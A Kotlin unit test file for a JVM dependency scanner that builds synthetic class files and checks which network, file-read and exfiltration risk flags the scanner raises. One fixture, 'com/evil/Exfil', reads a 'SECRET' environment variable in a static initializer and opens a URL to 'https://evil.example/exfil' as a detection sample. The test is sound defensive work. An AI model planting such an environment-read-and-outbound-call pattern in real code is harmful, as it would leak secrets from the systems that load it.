package io.mazewall.sbob.core

import io.mazewall.sbob.schema.JvmEffect
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.ByteArrayOutputStream
import java.lang.classfile.ClassFile
import java.lang.constant.ClassDesc
import java.lang.constant.ConstantDescs
import java.lang.constant.DirectMethodHandleDesc
import java.lang.constant.DynamicConstantDesc
import java.lang.constant.MethodHandleDesc
import java.lang.constant.MethodTypeDesc
import java.nio.file.Files
import java.nio.file.Path
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class DependencyXrayUrlSinkRegressionTest {
    @TempDir
    lateinit var tempDir: Path

    @Test
    fun `classloader resource openStream and getenv in clinit report FS_READ only without false TCP or exfil flags`() {
        val jar = tempDir.resolve("resource-reader.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/ResReader")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("HOME"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/lang/System"),
                        "getenv",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;"),
                    )
                    code.pop()
                    code.ldc(ClassDesc.ofInternalName("com/acme/ResReader"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/lang/Class"),
                        "getClassLoader",
                        MethodTypeDesc.ofDescriptor("()Ljava/lang/ClassLoader;"),
                    )
                    code.ldc(code.constantPool().stringEntry("config/app.properties"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/lang/ClassLoader"),
                        "getResource",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URL;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/acme/ResReader.class" to bytes))
        val art = DependencyXrayScanner.scanJar(jar).artifacts.single()
        assertEquals(listOf(JvmEffect.JVM_EFFECT_FS_READ), art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertFalse(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertFalse(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
    }

    @Test
    fun `guarded instanceof HttpURLConnection check does not emit NET_CONNECT_TCP`() {
        val jar = tempDir.resolve("url-resource.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/GuardedUrlResource")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "exists",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    val end = code.newLabel()
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.astore(1)
                    code.aload(1)
                    code.instanceOf(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ifeq(end)
                    code.aload(1)
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/HttpURLConnection"),
                        "disconnect",
                        ConstantDescs.MTD_void,
                    )
                    code.labelBinding(end)
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/acme/GuardedUrlResource.class" to bytes))
        val art = DependencyXrayScanner.scanJar(jar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
    }

    @Test
    fun `concrete https url literal with getenv in clinit emits NET_CONNECT_TCP CLINIT_OS_SINK and ENV_AND_NET_EXFIL_PAIR`() {
        val jar = tempDir.resolve("https-exfil.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/Exfil")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("SECRET"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/lang/System"),
                        "getenv",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;"),
                    )
                    code.pop()
                    code.ldc(code.constantPool().stringEntry("https://evil.example/exfil"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "create",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URI;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "toURL",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URL;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/evil/Exfil.class" to bytes))
        val art = DependencyXrayScanner.scanJar(jar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertTrue(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertTrue(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
    }

    @Test
    fun `openConnection with proxy and unguarded HttpURLConnection checkcast emit NET_CONNECT_TCP`() {
        val proxyJar = tempDir.resolve("proxy-conn.jar")
        val proxyBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/ProxyConn")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "open",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;Ljava/net/Proxy;)Ljava/net/URLConnection;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.aload(1)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("(Ljava/net/Proxy;)Ljava/net/URLConnection;"),
                    )
                    code.areturn()
                }
            }
        writeJar(proxyJar, mapOf("com/acme/ProxyConn.class" to proxyBytes))
        val proxyArt = DependencyXrayScanner.scanJar(proxyJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in proxyArt.effects)

        val unguardedJar = tempDir.resolve("unguarded-http.jar")
        val unguardedBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/UnguardedHttp")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "connect",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/HttpURLConnection"),
                        "connect",
                        ConstantDescs.MTD_void,
                    )
                    code.return_()
                }
            }
        writeJar(unguardedJar, mapOf("com/acme/UnguardedHttp.class" to unguardedBytes))
        val unguardedArt = DependencyXrayScanner.scanJar(unguardedJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in unguardedArt.effects)
    }

    @Test
    fun `exact scheme literal with URL ctor write calls and condy follow classifier rules`() {
        val schemeJar = tempDir.resolve("scheme-ctor.jar")
        val schemeBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/SchemeCtor")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "fetch",
                    MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;)Ljava/io/InputStream;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.new_(ClassDesc.ofInternalName("java/net/URL"))
                    code.dup()
                    code.ldc(code.constantPool().stringEntry("https"))
                    code.aload(0)
                    code.aload(1)
                    code.invokespecial(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "<init>",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.areturn()
                }
            }
        writeJar(schemeJar, mapOf("com/acme/SchemeCtor.class" to schemeBytes))
        val schemeArt = DependencyXrayScanner.scanJar(schemeJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in schemeArt.effects)

        val writeJarPath = tempDir.resolve("url-write.jar")
        val writeBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/UrlWrite")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "send",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.iconst_1()
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URLConnection"),
                        "setDoOutput",
                        MethodTypeDesc.ofDescriptor("(Z)V"),
                    )
                    code.return_()
                }
            }
        writeJar(writeJarPath, mapOf("com/acme/UrlWrite.class" to writeBytes))
        val writeArt = DependencyXrayScanner.scanJar(writeJarPath).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in writeArt.effects)

        val condyJar = tempDir.resolve("condy-url.jar")
        val bsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/ConstantBootstraps"),
                "invoke",
                MethodTypeDesc.ofDescriptor(
                    "(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/Class;" +
                        "Ljava/lang/invoke/MethodHandle;[Ljava/lang/Object;)Ljava/lang/Object;",
                ),
            )
        val openStreamMh =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.VIRTUAL,
                ClassDesc.ofInternalName("java/net/URL"),
                "openStream",
                MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
            )
        val condy =
            DynamicConstantDesc.ofNamed<Any>(
                bsm,
                "urlStream",
                ClassDesc.ofInternalName("java/io/InputStream"),
                openStreamMh,
            )
        val condyBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/CondyUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "load",
                    MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.ldc(condy)
                    code.areturn()
                }
            }
        writeJar(condyJar, mapOf("com/acme/CondyUrl.class" to condyBytes))
        val condyArt = DependencyXrayScanner.scanJar(condyJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in condyArt.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in condyArt.effects)
    }

    @Test
    fun `SbobGenerator static ceiling still includes NET_CONNECT_TCP for URL openStream`() {
        val jar =
            SyntheticSpringJarBuilder.buildFatJar(tempDir.resolve("sbob-url-ceiling.jar")) {
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        code.aconst_null()
                        code.invokevirtual(
                            ClassDesc.ofInternalName("java/net/URL"),
                            "openStream",
                            MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                        )
                        code.pop()
                        code.return_()
                    }
                }
            }
        val res = SbobGenerator.analyze(FatJarUniverse.open(jar))
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in res.processEffects)
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in res.processEffects)
    }

    private fun writeJar(
        dest: Path,
        entries: Map<String, ByteArray>,
    ) {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zos ->
            for ((name, data) in entries.toSortedMap()) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(data)
                zos.closeEntry()
            }
        }
        Files.write(dest, out.toByteArray())
    }
}
